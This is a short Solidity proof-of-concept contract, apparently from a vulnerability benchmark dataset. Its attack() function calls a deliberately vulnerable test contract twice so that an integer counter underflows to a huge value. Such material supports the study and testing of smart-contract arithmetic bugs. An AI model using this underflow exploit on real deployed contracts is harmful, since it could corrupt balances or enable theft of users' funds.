pragma solidity ^0.4.24;

import "../dataset/arithmetic/integer_overflow_multitx_onefunc_feasible.sol";

contract IntegerOverflowAttack {
    IntegerOverflowMultiTxOneFuncFeasible public victim;

    constructor(address _victim) public {
        victim = IntegerOverflowMultiTxOneFuncFeasible(_victim);
    }

    // First call initializes, second call triggers the underflow.
    function attack() public {
        victim.run(0);   // sets initialized = 1 and returns
        victim.run(2);   // count (1) - 2 underflows to a huge value
    }

    function victimCount() public view returns (uint256) {
        return victim.count();
    }
}
